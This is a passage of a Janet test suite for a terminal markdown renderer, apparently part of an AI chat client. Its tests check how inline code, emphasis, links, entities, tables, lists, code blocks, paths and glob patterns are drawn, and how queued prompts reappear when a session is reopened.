    [text ;(map |(string/slice text ($ :start) ($ :end)) (filter |(= :inline-code ($ :tone)) spans))])
  (def src "Use ``a `b` c`` and `` `x` `` for backticks, **bold with *inner* and `code`** then done.")
  (check (deep= ["Use a `b` c and `x` for backticks, bold with inner and code then done." "a `b` c" "`x`" "code"] (code src))
         (string/format "%q" (code src)))
  (check (deep= ["a `` b ` c"] (code "a `` b ` c")) "runs that match none are text")
  (check (deep= @["``a`|b``" "c"] (md/table-row-cells "| ``a`|b`` | c |")) "a pipe in one stays in its table cell"))

(deftest "markdown: bold, code and a link's label go on across a paragraph's line break, not past the paragraph"
  (defn drawn [src]
    (seq [l :in (md/markdown-llines src :width 60)]
      (def [text spans] (md/compact-inline-text (l :text) (l :spans)))
      [text ;(map |(string/slice text ($ :start) ($ :end)) (filter |(or ($ :bold) ($ :link) (= :inline-code ($ :tone))) spans))]))
  (each [src want] [["a **two\nlines** b" @[["a two" "two"] ["lines b" "lines"]]]
                    ["a `b c\nd e` f" @[["a b c" "b c"] ["d e f" "d e"]]]
                    ["- a **two\n  lines** b" @[["• a two" "two"] ["  lines b" "lines"]]]
                    ["> a **two\n> lines** b" @[["▌ a two" "two"] ["▌ lines b" "lines"]]]
                    ["see [the\ndocs](https://a.b/c)" @[["see the" "the"] ["docs" "docs"]]]
                    ["a **two\n\nlines** b" @[["a **two"] [""] ["lines** b"]]]
                    ["- a **two\n- lines** b" @[["• a **two"] ["• lines** b"]]]]
    (check (deep= want (drawn src)) (string/format "%q: %q" src (drawn src))))
  # A line whose bold goes on below is no heading of its own.
  (check (= :prose ((first (md/markdown-llines "**two\nlines** b" :width 60)) :role)) "no lead over half a phrase"))

(deftest "markdown: a mail address opens a mail, and a link with nothing to open is drawn as text"
  (defn links [src] (map |[($ :tone) ($ :link)] (filter |(or ($ :link) (= :link ($ :tone))) (md/inline-spans src 0))))
  (each [src want] [["<mailto:sam@example.com>" "mailto:sam@example.com"] ["<sam@example.com>" "mailto:sam@example.com"]
                    ["[Sam](mailto:sam@example.com)" "mailto:sam@example.com"]]
    (check (deep= @[[:link want]] (links src)) (string/format "%s: %q" src (links src))))
  (each src ["[top](#anchor)" "[x](javascript:y)"]
    (check (deep= @[] (links src)) (string/format "%s: %q" src (links src)))))

(deftest "markdown: entities, a <br> in a table's cell and a title over ==== are drawn as what they say"
  (defn shown [src] (map lay/shown-text (filter |(not ($ :rule)) (md/markdown-llines src :width 100))))
  (check (deep= @["1 < 2 && 3 > 2 ok. &lt; &lt;"] (shown "1 &lt; 2 &amp;&amp; 3 &gt; 2&nbsp;ok. `&lt;` \\&lt;")) (string/format "%q" (shown "1 &lt; 2 &amp;&amp; 3 &gt; 2&nbsp;ok. `&lt;` \\&lt;")))
  (check (deep= @["&gt; no quote, *no* mark" ] (shown "\\&gt; no quote, \\*no\\* mark")) "an escaped one stays")
  (check (= "> a" (string/trim (first (shown "&gt; a")))) "one never starts a quote")
  (check (deep= @["A     │ B" "line  │ x" "break │  "] (shown "| A | B |\n|---|---|\n| line<br>break | x |")) (string/format "%q" (shown "| A | B |\n|---|---|\n| line<br>break | x |")))
  (def ls (md/markdown-llines "Setext heading one\n==================\ntext" :width 60))
  (check (deep= @["Setext heading one" "text"] (map |($ :text) ls)) (string/format "%q" (map |($ :text) ls)))
  (check (= :title-band (get-in ls [0 :ground 0])) "a title's band"))

(deftest "markdown: a list nested with tabs draws as one nested with spaces, a fence in it too"
  (defn drawn [src] (map |[($ :text) ($ :hang) ($ :role)] (md/markdown-llines src :width 60)))
  (check (deep= (drawn "- a\n    - b\n        - c") (drawn "- a\n\t- b\n\t\t- c")) (string/format "%q" (drawn "- a\n\t- b\n\t\t- c")))
  (check (deep= (drawn "1. x\n    ```bash\n    echo\n    ```\nafter") (drawn "1. x\n\t```bash\n\techo\n\t```\nafter"))
         (string/format "%q" (drawn "1. x\n\t```bash\n\techo\n\t```\nafter"))))

(deftest "markdown: a table of one column is a table; prose with a lone pipe is not"
  (def ls (md/markdown-llines "| Rule |\n|:--|\n| Only one column |" :width 60))
  (check (deep= @["Rule" "Only one column"] (map |(string/trim ($ :text)) ls)) (string/format "%q" (map |($ :text) ls)))
  (check (= :heading-band (get-in ls [0 :ground 0])) "its header stands on a band")
  (def long (md/markdown-llines (string "| Rule |\n|---|\n| " (string/repeat "word " 30) "|") :width 40))
  (check (all |(<= (uitext/display-width ($ :text)) 40) long) (string/format "a long cell wraps: %q" (map |($ :text) long)))
  (check (not (some |(string/find "|" ($ :text)) long)) "no raw pipe")
  (check (deep= @["either way |" "|---|"] (map |($ :text) (md/markdown-llines "either way |\n|---|" :width 60))) "prose stays prose"))

(deftest "a session reopened mid-turn shows its queued and steered prompts, and a stop gives them back"
  (def sent @[])
  (def model (m/make-model :session-id "s-1" :client @{:session-id "s-1" :conn @{:send (fn [f] (array/push sent f))}}))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 120 36))
  (defn payload [p] (frame/update model @{:type :gateway-frame :frame {"payload" p}}) (frame/update model (msg/tick)))
  (defn shown? [s] (some |(string/find s $) (map mouse/plain-frame-row (frame/compose-frame model))))
  (frame/switch-session model "s-2")
  (frame/switch-session model "s-1")
  (payload {"type" "session_stream_resumed" "replay_chunk_index" 0 "replay_chunk_final" true
            "pending_prompts" [{"prompt_id" "c-s" "text" "also say blue" "steer" true}
                               {"prompt_id" "c-q" "text" "say later" "steer" false}]
            "accumulated_frames" [{"event" (ev "turn.started" {"model" "m1" "provider" "mock"} "t1")}
                                  {"event" (ev "turn.input_committed" {"content" "run it" "disposition" "started" "role" "user"} "t1")}]})
  (check (shown? "joins the turn: also say blue") "the steer shows")
  (check (shown? "queued: say later") "the queued prompt shows")
  (check (shown? "1 queued prompt") "and is counted")
  (def [_ cmd] (frame/update model (msg/key :escape)))
  (cmd)
  (check (= "say later" (editor/value (model :editor))) (editor/value (model :editor)))
  (check (deep= @["withdraw_prompt" "cancel_turn"] (map |(get-in $ ["command" "type"]) sent)) (string/format "%q" sent))
  (check (= "c-q" (get-in sent [0 "command" "prompt_id"])) "withdrawn under the id the replay gave")
  (payload {"type" "session_stream_event" "frame" {"event" (ev "turn.cancelled" {} "t1")}})
  (check (= "also say blue\n\nsay later" (editor/value (model :editor))) (string "the untaken steer comes back too: " (editor/value (model :editor)))))

(deftest "markdown: ```npm install``` on one line is inline code, and what follows it is prose"
  (defn drawn [src] (map |[($ :role) (lay/shown-text $)] (md/markdown-llines src :width 60)))
  (def src "```npm install --save x```\n\nThen **restart** it.\n\n```{\"a\": 1}``` is the body.")
  (check (deep= @[[:prose "npm install --save x"] [:prose ""] [:prose "Then restart it."] [:prose ""] [:prose "{\"a\": 1} is the body."]] (drawn src))
         (string/format "%q" (drawn src)))
  (check (find |(= :inline-code ($ :tone)) ((first (md/markdown-llines src :width 60)) :spans)) "the words are inline code")
  (check (deep= @[[:prose "▌ npm i"] [:prose "▌ after"]] (drawn "> ```npm i```\n> after")) (string/format "%q" (drawn "> ```npm i```\n> after")))
  (check (deep= @[[:code "a`b"] [:code "x"] [:code ""]] (drawn "~~~ a`b\nx\n~~~")) (string/format "a ~ fence's label may hold one: %q" (drawn "~~~ a`b\nx\n~~~"))))

(deftest "markdown: the stars of arithmetic, of a quoted star and of a file pattern stay on screen"
  (defn shown [src] (map lay/shown-text (md/markdown-llines src :width 200)))
  (each src ["The area is 3*4*5 = 60 and the header is Accept: */* by default. In Python, \"*\" * 40 + \"*\" * 2 draws a rule."
             "(a+b)*(c+d)*(e+f)" "2*n*3, y*z and a[0]*b[0]*c" "'*' and '*'" "*_test.go and test_*.py" "test_*.py and *_test.py, lib/*_spec.d.ts"
             "Rename *.js and src/* too" "*/5 * * * * or */10 * * * *" "Accept: text/*, */*;q=0.8"]
    (check (deep= @[src] (shown src)) (string/format "%q" (shown src))))
  (defn styled [src]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
    [text ;(map |(string/slice text ($ :start) ($ :end)) (filter |($ :italic) spans))])
  (each [src want] [["foo*bar*baz" ["foo*bar*baz"]] ["*3 items* left" ["3 items left" "3 items"]] ["\"*em*\"" ["\"em\"" "em"]]
                    ["and/*or* (*x*)" ["and/*or* (x)" "x"]] ["*f*(x), *v2*" ["f(x), v2" "f" "v2"]]
                    ["*_test_* _*x*_" ["*_test_* _*x*_"]] ["**_both_** _**two**_" ["both two" "both" "two"]]]
    (check (deep= want (styled src)) (string/format "%s: %q" src (styled src)))))

(deftest "markdown: a list nested deeper than eight blanks keeps its marks, each item wrapping under its own words"
  (def words " item that is long enough to wrap in a window of eighty columns, I think so, yes it is")
  (defn check-list [marks src]
    (def ls (md/markdown-llines src :width 80))
    (check (deep= marks (map |(first (peg/match ~(* (any " ") (<- (to " "))) ($ :text))) ls)) (string/format "%q" (map |($ :text) ls)))
    (each l ls
      (check (= (l :hang) (uitext/display-width (string/slice (l :text) 0 (string/find "item" (l :text))))) (string/format "hangs under its words: %d %q" (l :hang) (l :text)))))
  (check-list @["•" "◦" "◦" "◦" "◦"]
              (string/join (seq [i :range [0 5]] (string (string/repeat "    " i) "-" words)) "\n"))
  (check-list @["•" "◦" "◦" "◦" "◦" "◦" "◦"]
              (string/join (seq [i :range [0 7]] (string (string/repeat "  " i) "-" words)) "\n"))
  (check-list @["1." "◦" "◦" "◦" "◦"]
              (string "1." words "\n" (string/join (seq [i :range [0 4]] (string "   " (string/repeat "    " i) "-" words)) "\n")))
  (def far "text\n\n            - no list is open")
  (check (= "            - no list is open" ((last (md/markdown-llines far :width 80)) :text)) "with no item open the limit stays"))

(deftest "markdown: a code fence on a list item's own line is a block under its mark, and the next item a list item"
  (defn drawn [src] (map |[(if (indexed? ($ :role)) (($ :role) 0) ($ :role)) (string/trimr (lay/shown-text $))] (md/markdown-llines src :width 60)))
  (defn bold [src] (seq [l :in (md/markdown-llines src :width 60) s :in (l :spans) :when (and (s :bold) (not (s :hidden)) (= :inline-strong (s :tone)))] (string/slice (l :text) (s :start) (s :end))))
  (def src "Do this:\n1. ```bash\n   npm i\n     deep\n   ```\n2. Then **go**.\nThat is all.")
  (check (deep= @[[:prose "Do this:"] [:ordinal "1."] [:code "bash"] [:code "npm i"] [:code "  deep"] [:code ""] [:prose ""] [:ordinal "2. Then go."] [:prose "That is all."]] (drawn src))
         (string/format "%q" (drawn src)))
  (check (deep= @["go"] (bold src)) (string/format "%q" (bold src)))
  (def js "- ```js\n  let x\n  ```\n- after")
  (check (deep= @[[:prose "•"] [:code "js"] [:code "let x"] [:code ""] [:prose ""] [:prose "• after"]] (drawn js)) (string/format "%q" (drawn js)))
  (def quoted "> 1. ```bash\n>    npm i\n>    ```\n> 2. Then **go**.\nafter")
  (check (deep= @[[:prose "▌ 1."] [:code "▌ bash"] [:code "▌ npm i"] [:code "▌"] [:prose ""] [:prose "▌ 2. Then go."] [:prose "after"]] (drawn quoted))
         (string/format "%q" (drawn quoted)))
  (def nested "> - a\n>   - b\n>     ```js\n>     let x\n>     ```\n> - c")
  (check (deep= @[[:prose "▌ • a"] [:prose "▌   ◦ b"] [:prose ""] [:code "▌ js"] [:code "▌ let x"] [:code "▌"] [:prose ""] [:prose "▌ • c"]] (drawn nested))
         (string/format "a fence under a quoted item: %q" (drawn nested)))
  (def around "- a\n  > - q\n  b\n> r\n  c")
  (check (deep= @[["• a" 2] ["  ▌ • q" 6] ["  b" 2] ["▌ r" 2] ["  c" 0]] (map |[($ :text) ($ :hang)] (md/markdown-llines around :width 60)))
         (string/format "an item goes on after a quote in it, not after one at the margin: %q" (map |[($ :text) ($ :hang)] (md/markdown-llines around :width 60)))))

(deftest "markdown: a table in a quote is a table behind the quote's bar, as a grid and as records"
  (def src "> Options:\n>\n> | Flag | Meaning |\n> |---|---|\n> | `-a` | all of them |\n> | `-b` | *both* |\n>\n> after\nout")
  (defn rows [src w &opt arriving] (map string/trimr ((lay/llines-rows (md/markdown-llines src :width w :arriving arriving) w) 1)))
  (check (deep= @["   ▌ Options:" "   ▌" "   ▌ Flag │ Meaning" "   ▌ -a   │ all of them" "   ▌ -b   │ both" "   ▌" "   ▌ after" "   out"] (rows src 80))
         (string/format "%q" (rows src 80)))
  (def ls (md/markdown-llines src :width 80))
  (check (= :heading-band (get-in ls [2 :ground 0])) "its header stands on a band")
  (check (= 5 (get-in ls [2 :ground 1])) (string/format "which starts past the bar: %q" (get-in ls [2 :ground])))
  (def long "> > | Option | What it does | Default |\n> > |---|---|---|\n> > | colour-scheme | picks the colours the whole window is drawn in | automatic |\n> > | b | c | d |")
  (each w [30 60]
    (def drawn (rows long w))
    (check (all |(string/has-prefix? "   ▌ ▌ " (string $ " ")) drawn) (string/format "every row at %d has both bars: %q" w drawn))
    (check (all |(<= (uitext/display-width $) w) drawn) (string/format "and fits: %q" drawn))
    (check (not (some |(string/find "|" $) drawn)) "no raw pipe")
    (check (some |(string/find "────" $) drawn) (string/format "rows are told apart: %q" drawn)))
  (check (deep= @["   ▌ x"] (rows "> x\n> | a | b |" 60 true)) "an arriving header waits for its separator, as one out of a quote does")
  (check (deep= @["   a │ b" "   1 │ 2" "" "   ▌ x | y"] (rows "| a | b |\n|---|---|\n| 1 | 2 |\n> x | y" 60)) "a quote under a table is no row of it"))

(deftest "markdown: a table row of more cells than its header keeps every one of them, in its last column"
  (def src "| Option | Type | Default |\n|---|---|---|\n| mode | \"fast\" | \"slow\" | \"quick\" |\n| size | number | 10 | |")
  (defn texts [w] (map |(string/trimr ($ :text)) (filter |(not ($ :rule)) (md/markdown-llines src :width w))))
  (check (deep= @["Option │ Type   │ Default" `mode   │ "fast" │ "slow" | "quick"` "size   │ number │ 10"] (texts 80)) (string/format "%q" (texts 80)))
  (def records (string/join (texts 20) "\n"))
  (check (not (string/find "│" records)) (string "20 columns: records\n" records))
  (each word ["mode" `"fast"` `"slow"` `"quick"` "size" "number" "10"]
    (check (string/find word records) (string word " is on screen:\n" records)))
  (def one (map |(string/trimr ($ :text)) (md/markdown-llines "| Rule |\n|---|\n| a | b |" :width 60)))
  (check (deep= @["Rule" "a | b"] one) (string/format "a table of one column too: %q" one)))

(deftest "markdown: named and numbered entities are drawn as their characters, and a <br> breaks its line"
  (defn shown [src] (map lay/shown-text (md/markdown-llines src :width 100)))
  (def src "Entities: x &rarr; y &mdash; z &hellip; &times; &#8594; &#x2192; &#39;&#124;")
  (check (deep= @["Entities: x → y — z … × → → '|"] (shown src)) (string/format "%q" (shown src)))
  (each src ["&nosuch; &#0; &#10; &#27; &#x9b; &#55296; &#x110000; &#8203; & &;" "`&rarr; a<br>b`" "\\<br>"]
    (def want (string (peg/replace-all ~(set "`\\") "" src)))
    (check (deep= @[want] (shown src)) (string/format "stays as written: %q" (shown src))))
  (each [src want] [["First line<br>second line<br/>third." @["First line" "second line" "third."]]
                    ["a<BR />\nb<br>" @["a" "b"]]
                    ["a<br><br>b" @["a" "" "b"]]
                    ["- a<br>b\n- c" @["• a" "  b" "• c"]]
                    ["> - a<br>b" @["▌ • a" "▌   b"]]
                    ["- a\n  b<br>c" @["• a" "  b" "  c"]]
                    ["see **two<br>lines** x" @["see two" "lines x"]]
                    ["## a<br>b" @["a" "b"]]
                    ["| A |\n|---|\n| x<br> |" @["A" "x"]]]
    (check (deep= want (shown src)) (string/format "%q: %q" src (shown src))))
  (def bold (map |(map (fn [s] (string/slice ($ :text) (s :start) (s :end))) (filter |($ :bold) ($ :spans))) (md/markdown-llines "see **two<br>lines** x" :width 60)))
  (check (deep= @[@["two"] @["lines"]] bold) (string/format "bold goes on past it: %q" bold))
  # A numbered item's second line stands under its first one's words.
  (def rows (map string/trimr ((lay/llines-rows (md/markdown-llines "9. a<br>b\n10. c" :width 60) 60) 1)))
  (defn col [word] (some |(string/find word $) rows))
  (check (= (col "a") (col "b") (col "c")) (string/format "%q" rows)))

(deftest "markdown: powers and products of names keep their stars, across the words between them too"
  (defn shown [src] (map lay/shown-text (md/markdown-llines src :width 200)))
  (each src ["2**10 = 1024 and 2**20 = 1048576, so x**2 + y**2 = z**2." "(a+b)**2 + (c+d)**2" "Only one power 2**10 here. (a+b)**2"
             "x**n + y**n, (a+b)**n + (c+d)**n, arr[i]**2 + arr[j]**2"
             "Set total = price*qty + tax*rate before rounding. The area is w*h and the volume is w*h*d."
             "Euler: e^(i*pi) + 1 = 0, f(x) = 2*x + 3*y" "O(n*m) and O(n*log n), kernel*size + bias*2, x*y + z*(w)"]
    (check (deep= @[src] (shown src)) (string/format "%q" (shown src))))
  (defn styled [src key]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
    (map |(string/slice text ($ :start) ($ :end)) (filter |($ key) spans)))
  (each [src key want] [["**bold**text" :bold @["bold"]] ["te**xt**" :bold @["xt"]] ["**3 items**" :bold @["3 items"]] ["**Note:**text and/**or**" :bold @["Note:" "or"]]
                        ["**Compute 2**10 first** then" :bold @["Compute 2**10 first"]] ["使用**两个 词**来 **共**3个" :bold @["两个 词" "共"]]
                        ["foo*bar*baz" :italic @[]] ["*Ctrl*+*C*" :italic @["Ctrl" "C"]] ["*two words*" :italic @["two words"]]]
    (check (deep= want (styled src key)) (string/format "%s: %q" src (styled src key)))))

(deftest "markdown: a Python name keeps its underscores beside a dot, a call, a folder's slash or an ="
  (defn shown [src] (map lay/shown-text (md/markdown-llines src :width 200)))
  (each src ["Call obj.__init__() first; delete __pycache__/ after. Compare self.__class__.__name__ too."
             "def __init__(self): and export __FOO__=1 and __all__ = [x]" "x.__dict__[k], __a_b__(1) and src/__tests__/a.js"]
    (check (deep= @[src] (shown src)) (string/format "%q" (shown src))))
  (defn bold [src]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
    [text ;(map |(string/slice text ($ :start) ($ :end)) (filter |($ :bold) spans))])
  (each [src want] [["__bold words__ (x)" ["bold words (x)" "bold words"]] ["(__in bold__)" ["(in bold)" "in bold"]] ["It is __in bold__." ["It is in bold." "in bold"]]
                    ["__Note:__ x" ["Note: x" "Note:"]] ["**call x.__init__() now**" ["call x.__init__() now" "call x.__init__() now"]]]
    (check (deep= want (bold src)) (string/format "%s: %q" src (bold src)))))

(deftest "markdown: a Windows path and a formula keep their backslashes, an escaped mark drops its own"
  (defn shown [src] (map lay/shown-text (md/markdown-llines src :width 200)))
  (each src [`The key is in C:\Users\me\.ssh\config and the share is \\server\share.` `在C:\a\_b\*.log 和 C:\x\*.tmp`
             `\( \|x\| \) and \[ \int_0^1 x^2 \, dx = \frac{1}{3} \]` `f(x)\, dx`]
    (check (deep= @[src] (shown src)) (string/format "%q" (shown src))))
  (each [src want] [[`1\. \*no\* a\_b \$5 \(optional\) \[WIP\] \# \&gt;` `1. *no* a_b $5 \(optional\) [WIP] # &gt;`]
                    [`**C:\Users\me** and "C:\\Users\\me"` `C:\Users\me and "C:\\Users\\me"`]
                    [`\(unclosed_ x` `\(unclosed_ x`]]
    (check (deep= @[want] (shown src)) (string/format "%s: %q" src (shown src)))))

(deftest "markdown: code indented four columns after a blank line is a code block, drawn letter for letter"
  (defn drawn [src] (map |[(if (indexed? ($ :role)) (($ :role) 0) ($ :role)) (string/trimr (lay/shown-text $))] (md/markdown-llines src :width 60)))
  (each [src want]
    [["Use the indented form:\n\n    x = w*h\n    print(__name__)\n\n      ls build/*_a* *_b*\n    # 1\n\nand **then** go"
      @[[:prose "Use the indented form:"] [:prose ""] [:code ""] [:code "x = w*h"] [:code "print(__name__)"] [:code ""] [:code "  ls build/*_a* *_b*"] [:code "# 1"] [:code ""]
        [:prose ""] [:prose "and then go"]]]
     ["    a*b*c\nx" @[[:code ""] [:code "a*b*c"] [:code ""] [:prose ""] [:prose "x"]]]
     ["a\n\n\tx = *y*\n\t\tz" @[[:prose "a"] [:prose ""] [:code ""] [:code "x = *y*"] [:code "    z"] [:code ""]]]
     ["> said\n>\n>     a*b*c\n> x" @[[:prose "▌ said"] [:prose "▌"] [:prose ""] [:code "▌"] [:code "▌ a*b*c"] [:code "▌"] [:prose ""] [:prose "▌ x"]]]
     ["1. x\n\n       a*b*c\n\n   *y*" @[[:ordinal "1. x"] [:prose ""] [:code ""] [:code "a*b*c"] [:code ""] [:prose ""] [:prose "   y"]]]
     # A paragraph goes on however far it is indented, and an item has its own.
     ["a\n    *b*" @[[:prose "a"] [:prose "    b"]]]
     ["- a\n  - b\n    - c\n\n      *of c*\n\n    *of b*\n\n  *of a*"
      @[[:prose "• a"] [:prose "  ◦ b"] [:prose "    ◦ c"] [:prose ""] [:prose "      of c"] [:prose ""] [:prose "    of b"] [:prose ""] [:prose "  of a"]]]
     ["- [x] a\n\n    *in a*" @[[:prose "▣ a"] [:prose ""] [:prose "    in a"]]]
     ["100. a\n\n    *in a*\n\n    *too*" @[[:ordinal "100. a"] [:prose ""] [:prose "    in a"] [:prose ""] [:prose "    too"]]]
     ["10. a\n   - b\n\n    *of a*" @[[:ordinal "10. a"] [:prose "   ◦ b"] [:prose ""] [:prose "    of a"]]]]
    (check (deep= want (drawn src)) (string/format "%q: %q" src (drawn src))))
  (def ls (md/markdown-llines "a\n\n    x" :width 60))
  (check (= :slab (get-in ls [3 :ground 0])) "it stands on a slab"))

(deftest "markdown: a list item's table, heading and quote stand at its column, without their raw marks"
  (defn rows [src w] (map string/trimr ((lay/llines-rows (md/markdown-llines src :width w) w) 1)))
  (def table "1. Pick a flag:\n   - Common ones\n\n     | Flag | Meaning |\n     |---|---|\n     | `-a` | all of them |\n\n   - As the guide says:\n\n     > Never run this **twice**.\n     > | a | b |\n     > |---|---|\n     > | 1 | 2 |")
  (check (deep= @["  1. Pick a flag:" "      ◦ Common ones" "" "        Flag │ Meaning" "        -a   │ all of them" "" "      ◦ As the guide says:" ""
                  "        ▌ Never run this twice." "        ▌ a │ b" "        ▌ 1 │ 2"]
                (rows table 80))
         (string/format "%q" (rows table 80)))
  (def head (find |(string/find "Flag" ($ :text)) (md/markdown-llines table :width 80)))
  (check (= [:heading-band 8] (tuple/slice (head :ground) 0 2)) (string/format "the header's band starts there too: %q" (head :ground)))
  (def narrow (rows "1. x\n\n   | Option | What it does | Default |\n   |---|---|---|\n   | colour-scheme | picks the colours of the window | automatic |\n   | b | c | d |" 30))
  (check (all |(and (string/has-prefix? "      " (string $ "      ")) (<= (uitext/display-width $) 30)) (array/slice narrow 2)) (string/format "as records too: %q" narrow))
  (check (some |(string/find "───" $) narrow) "told apart by a rule")
  (defn heads [src] (seq [l :in (md/markdown-llines src :width 60) :when (and (l :bold) (= :subheading (l :tone)))] (lay/shown-text l)))
  (each [src want] [["2. ### Build `now` ##\n   text" @["2. Build now"]] ["- a\n  ## In *it*\n  text" @["  In it"]] ["- ## a\n  > # b\n\n   ## c" @["• a" "  ▌ b" "  c"]]
                    ["> ## q\n> text" @["▌ q"]] ["- #1 is\n- # one" @["• one"]]]
    (check (deep= want (heads src)) (string/format "%q: %q" src (heads src))))
  (check (deep= @["   • a" "" "     A │ B" "     1 │ 2"] (rows "- a\n\n\t| A | B |\n\t|---|---|\n\t| 1 | 2 |" 60)) (string/format "a table indented by tabs: %q" (rows "- a\n\n\t| A | B |\n\t|---|---|\n\t| 1 | 2 |" 60)))
  (check (deep= @["x" "Title"] (map |($ :text) (md/markdown-llines "x\n  ## Title" :width 60))) "a heading may stand a few blanks in"))

(deftest "markdown: the stars of a folder at any depth stay on screen, a bold path keeps its style"
  (defn drawn [src]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
    [text ;(map |(string/slice text ($ :start) ($ :end)) (filter |(or ($ :bold) ($ :link)) spans))])
  (each src ["Exclude **/node_modules/** and **/dist/** from the build."
             `"exclude": ["**/*.spec.ts", "dist/**"], and "include": ["src/**", "test/**"]`
             "Run prettier '**/*.js' '**/*.css' and add !**/*.d.ts and !**/dist/** to the list."
             "**/node_modules/**" "(src/**) and (test/**), 'src/**/x/**'" "{**/a.js,**/b.js} **/*.{ts,tsx} **/[a-z]*.ts **/__tests__/** **/*_test.go"
             `"**/foo.ts", "src/**"; path=**/x.js path=**/y.js` "ignore **/out and lib/**" "排除**/node_modules/**和**/dist/**。src/**、test/**"]
    (check (deep= [src] (drawn src)) (string/format "%q" (drawn src))))
  (each [src want] [["**/etc** and **~/.bashrc**, either/**or**" ["/etc and ~/.bashrc, either/or" "/etc" "~/.bashrc" "or"]]
                    # With a / at both ends it is a file pattern, whatever its folders.
                    ["**/usr/bin/**, y" ["**/usr/bin/**, y"]]
                    ["**/compact** and **/clear**" ["/compact and /clear" "/compact" "/clear"]]
                    ["**/new is a command** x" ["/new is a command x" "/new is a command"]]
                    ["**src/** holds it, \"**src/**\" too, and/**src/** here" ["src/ holds it, \"src/\" too, and/src/ here" "src/" "src/" "src/"]]
                    ["**Exclude **/dist/** and more** x" ["Exclude **/dist/** and more x" "Exclude **/dist/** and more"]]
                    ["**Exclude **/*.ts** x" ["Exclude **/*.ts x" "Exclude **/*.ts"]]
                    ["**Run \"src/**\" now** x" ["Run \"src/**\" now x" "Run \"src/**\" now"]]
                    ["**/dist/** is **bold**" ["**/dist/** is bold" "bold"]]
                    ["\"src/**\" is **the \"x\" one**" ["\"src/**\" is the \"x\" one" "the \"x\" one"]]
                    ["**\"yes\"**/**\"no\"**" ["\"yes\"/\"no\"" "\"yes\"" "\"no\""]]]
    (check (deep= want (drawn src)) (string/format "%s: %q" src (drawn src))))
  (check (deep= @["Folder" "**/node_modules/**"] (map |(string/trim ($ :text)) (md/markdown-llines "| Folder |\n|---|\n| **/node_modules/** |" :width 60))) "in a table's cell too"))

(deftest "markdown: a known Python name keeps its underscores in plain words, as one in quotes does"
  (defn drawn [src]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
    [text ;(map |(string/slice text ($ :start) ($ :end)) (filter |($ :bold) spans))])
  (each src [`Without the guard if __name__ == "__main__": main() it runs on import. Override __init__ and __repr__ in Base, and set __version__ or __all__.`
             "__init__" "(__call__), __FILE__." `set "__esModule__" or '__x_y__'`]
    (check (deep= [src] (drawn src)) (string/format "%q" (drawn src))))
  (each [src want] [["a __strong__ b" ["a __strong__ b"]] ["__bold words__" ["bold words" "bold words"]] ["(__in bold__), __Note:__ x" ["(in bold), Note: x" "in bold" "Note:"]]
                    ["**__init__** runs" ["__init__ runs" "__init__"]] ["__init the name__ x" ["init the name x" "init the name"]] ["\"__two words__\"" ["\"two words\"" "two words"]]]
    (check (deep= want (drawn src)) (string/format "%s: %q" src (drawn src)))))

(deftest "markdown: an index and a call, or a lambda, is no link: its brackets and arguments stay on screen"
  (defn drawn [src]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
    [text ;(map |(string/slice text ($ :start) ($ :end)) (filter |($ :link) spans))])
  (each src ["Call handlers[name](event) and then rows[0](a). In C++: auto f = [this](int x) { return x; };"
             "[&](auto x) { … } and [this]() { return 1; }" "func Map[T any](s []T, f func(T) T) []T"
             "d[\"a\"](1), a[0][1](x), f()[0](x), g[T](std::move(x)) and on[key](e.target)"]
    (check (deep= [src] (drawn src)) (string/format "%q" (drawn src))))
  (each [src want] [["[docs](guide.md) and [TODO](my notes.md)" ["docs and TODO" "docs" "TODO"]]
                    ["see[docs](https://e.org), (a)[b](c/d) and x[1](notes.md)" ["seedocs, (a)b and x1" "docs" "b" "1"]]
                    ["[x](docs/my file) [y](file) [z](<my file>) [t](a \"T\")" ["x y z t" "x" "y" "z" "t"]]
                    ["word[1](#fn), a[Sam](mailto:s@e.org), 见[文档](guide)" ["word1, aSam, 见文档" "Sam" "文档"]]
                    ["code [string]() and [this file](a.md)" ["code [string]() and this file" "this file"]]]
    (check (deep= want (drawn src)) (string/format "%s: %q" src (drawn src)))))

(deftest "markdown: products of names in other scripts, and of names in braces, keep their stars"
  (defn drawn [src]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
    [text ;(map |(string/slice text ($ :start) ($ :end)) (filter |($ :italic) spans))])
  (each src ["The area is π*r*r, and σ*x + μ*y is the sum." "α*β + γ*δ, r*π*h and и*я*ж" "{a}*{b} + {c}*{d}" "largeur*côté + hauteur*été" "x²*y + z²*w, µ*m + ρ**n + τ**k"]
    (check (deep= [src] (drawn src)) (string/format "%q" (drawn src))))
  (each [src want] [["日*本*語 と *二 語*" ["日本語 と 二 語" "本" "二 語"]] ["foo*bar*baz" ["foo*bar*baz"]]
                    ["été *très bon* été, π *r s* q" ["été très bon été, π r s q" "très bon" "r s"]] ["«*un mot*» de l'*état major*" ["«un mot» de l'état major" "un mot" "état major"]]
                    ["a *x y* b {c} *d e* {f}" ["a x y b {c} d e {f}" "x y" "d e"]]]
    (check (deep= want (drawn src)) (string/format "%s: %q" src (drawn src)))))

(deftest "markdown: a path of a Windows share with a $, or after a variable, keeps its backslashes"
  (defn shown [src] (map lay/shown-text (md/markdown-llines src :width 200)))
  (each src [`Open \\wsl$\Ubuntu\home or %APPDATA%\.npmrc now.` `\\?\C:\x and \\.\pipe\x` `$env:APPDATA\.npm, ${env:TEMP}\_x and %ProgramFiles(x86)%\.a`]
    (check (deep= @[src] (shown src)) (string/format "%q" (shown src))))
  (each [src want] [[`\*no\* and 5\%, 100\_x\_` `*no* and 5\%, 100_x_`] [`~\$5 or \\$5, $x\_y and "%APPDATA%\\npm"` `~$5 or \\$5, $x_y and "%APPDATA%\\npm"`]]
    (check (deep= @[want] (shown src)) (string/format "%s: %q" src (shown src)))))

(deftest "markdown: a mark is hidden only where it plainly styles something, and drawn as written anywhere else"
  (defn drawn [src]
    (def [text spans] (md/compact-inline-text src (md/inline-spans src 0)))
    [text ;(map |(string/slice text ($ :start) ($ :end)) (filter |(or ($ :bold) ($ :italic) ($ :strike)) spans))])
  (each src [# Windows paths, relative and with a blank in them.
